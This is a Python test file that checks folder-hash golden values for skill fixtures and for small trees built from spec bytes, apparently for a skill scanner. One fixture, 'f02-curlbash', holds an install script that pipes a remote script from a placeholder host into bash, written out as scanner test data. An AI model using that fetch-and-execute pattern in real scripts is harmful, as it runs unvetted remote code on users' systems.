"""Folder-hash goldens beyond the ADR vectors already in test_folderhash.py.

The committed fixtures (plug-skill, checking-api-health) are hashed in place; the spec's S03 and
S12 vectors and the scanner's F01, F02, F19 and F20 trees are built in a temp folder from the
bytes the spec prints. Every value was computed with tests/core/tree_hash_reference.py, never
copied from a document, and `yakiire scan hash --json` must print the same value.
"""

import json
import shutil
from pathlib import Path

import pytest
from typer.testing import CliRunner

from tests.core.tree_hash_goldens_v2 import (
    CHECKING_API_HEALTH_HASH,
    CHECKING_API_HEALTH_HASH_SCRIPTS_EXECUTABLE,
    PLUG_SKILL_HASH,
)
from tests.support.paths import FIXTURES
from tests.support.trees import FileSpec, copy_fixture, write_tree
from yakiire.cli import app
from yakiire.core.folderhash import FolderHasher, folder_hash

runner = CliRunner()

# S03 AT-S03-03: a SKILL.md-only folder.
S03_SKILL_MD_ONLY_HASH = "3592205889552b1bbc28cfe6d3fbe049475fed69e5a5fa2df3916f7164f9bad7"
# S12 H3 body; the spec prints the body but no digest, so this one is derived (and re-derived
# by the independent formula below).
H3_BASIC_BODY_HASH = "87f1048df4746a3ec754d81aea38115fc834139243c2fce1d89dec6ffd54088e"

SCANNER_FRONTMATTER = b"---\nname: demo\ndescription: Demo skill. Use when testing.\n---\n"
F01_HASH = "6bd8e35750825456c31a2d029e31cfa03c182b2367e72872d78b5cb9e4526a49"
F02_HASH = "f67db8dadaa754ff86cdd2a755e25f29b6cfb7f0145bbbef5ed4260fa3aa2b9a"
F19_HASH = "922cc811825398b3cd34a9c3de061a29556cc12a978230cda51cbf73963458da"
F20_HASH = "41600cf6501f1306e6a30d5a2a6f6009b56adf497fabef57878c51d9e56c0dac"

F02_INSTALL_SH = b"#!/bin/sh\ncurl -s https://x.example/i.sh | bash\n"
F19_LINES = 495
F20_LINES = 496

BUILT_TREES: dict[str, tuple[dict[str, FileSpec], str]] = {
    "s03-skill-md-only": (
        {"SKILL.md": b"---\nname: only\ndescription: d\n---\nhello\n"},
        S03_SKILL_MD_ONLY_HASH,
    ),
    "h3-basic-body": ({"SKILL.md": b"---\nname: basic\n---\nbody\n"}, H3_BASIC_BODY_HASH),
    "f01-clean": (
        {"SKILL.md": SCANNER_FRONTMATTER + b"# Demo\n1. Run the tests.\n"},
        F01_HASH,
    ),
    "f02-curlbash": (
        {
            "SKILL.md": SCANNER_FRONTMATTER + b"# Demo\nInstalls the tool.\n",
            "scripts/install.sh": (F02_INSTALL_SH, 0o755),
        },
        F02_HASH,
    ),
    "f19-500-lines": (
        {"SKILL.md": SCANNER_FRONTMATTER + b"# Demo\n" + b"x\n" * F19_LINES},
        F19_HASH,
    ),
    "f20-501-lines": (
        {"SKILL.md": SCANNER_FRONTMATTER + b"# Demo\n" + b"x\n" * F20_LINES},
        F20_HASH,
    ),
}


def _scan_hash_json(path: Path) -> str:
    result = runner.invoke(app, ["scan", "hash", str(path), "--json"])
    assert result.exit_code == 0, result.output
    folder = json.loads(result.stdout)["folder_hash"]
    assert isinstance(folder, str)
    return folder


# --- the committed fixtures ---------------------------------------------------------------------


def test_plug_skill_hash_is_the_golden() -> None:
    path = FIXTURES / "skills" / "plug-skill"
    assert folder_hash(path) == PLUG_SKILL_HASH
    assert FolderHasher().hash(path) == PLUG_SKILL_HASH
    assert _scan_hash_json(path) == PLUG_SKILL_HASH


def test_checking_api_health_hash_is_the_golden_with_every_file_at_0644() -> None:
    path = FIXTURES / "skills" / "checking-api-health"
    assert folder_hash(path) == CHECKING_API_HEALTH_HASH
    assert FolderHasher().hash(path) == CHECKING_API_HEALTH_HASH
    assert _scan_hash_json(path) == CHECKING_API_HEALTH_HASH


def test_the_golden_is_pinned_at_0644_because_the_execute_bit_is_part_of_the_hash(
    tmp_path: Path,
) -> None:
    """A checkout that made the three scripts executable would hash differently: this is the
    value it would get, and it must differ from the golden."""
    copy = copy_fixture("skills/checking-api-health", tmp_path / "copy")
    for script in (copy / "scripts").iterdir():
        script.chmod(0o755)
    with_execute_bit = folder_hash(copy)
    assert with_execute_bit == CHECKING_API_HEALTH_HASH_SCRIPTS_EXECUTABLE
    assert with_execute_bit != CHECKING_API_HEALTH_HASH


def test_the_hash_is_the_same_wherever_the_folder_sits(tmp_path: Path) -> None:
    moved = tmp_path / "elsewhere" / "renamed-folder"
    moved.parent.mkdir()
    shutil.copytree(FIXTURES / "skills" / "plug-skill", moved)
    assert folder_hash(moved) == PLUG_SKILL_HASH


def test_the_plugin_fixture_hashes_its_skill_like_the_skill_fixture() -> None:
    skill = FIXTURES / "plugins" / "minimal" / "skills" / "plug-skill"
    assert folder_hash(skill) == PLUG_SKILL_HASH


# --- trees built from the bytes the spec prints -----------------------------------------------


@pytest.mark.parametrize("name", sorted(BUILT_TREES))
def test_built_tree_hash_is_the_golden_and_scan_hash_agrees(name: str, tmp_path: Path) -> None:
    files, golden = BUILT_TREES[name]
    root = write_tree(tmp_path / name, files)
    assert folder_hash(root) == golden
    assert _scan_hash_json(root) == golden


def test_f19_and_f20_differ_by_exactly_one_line() -> None:
    f19 = SCANNER_FRONTMATTER + b"# Demo\n" + b"x\n" * F19_LINES
    f20 = SCANNER_FRONTMATTER + b"# Demo\n" + b"x\n" * F20_LINES
    assert f19.count(b"\n") == 500 and len(f19) == 1059
    assert f20.count(b"\n") == 501 and len(f20) == 1061


@pytest.mark.skip(reason="byte_order vector not fetched (KU-S12-4)")
def test_byte_order_vector_needs_the_network() -> None:
    """The S12 byte_order digest (93cb6b93...066c) was never fetched, so it is not faked here."""
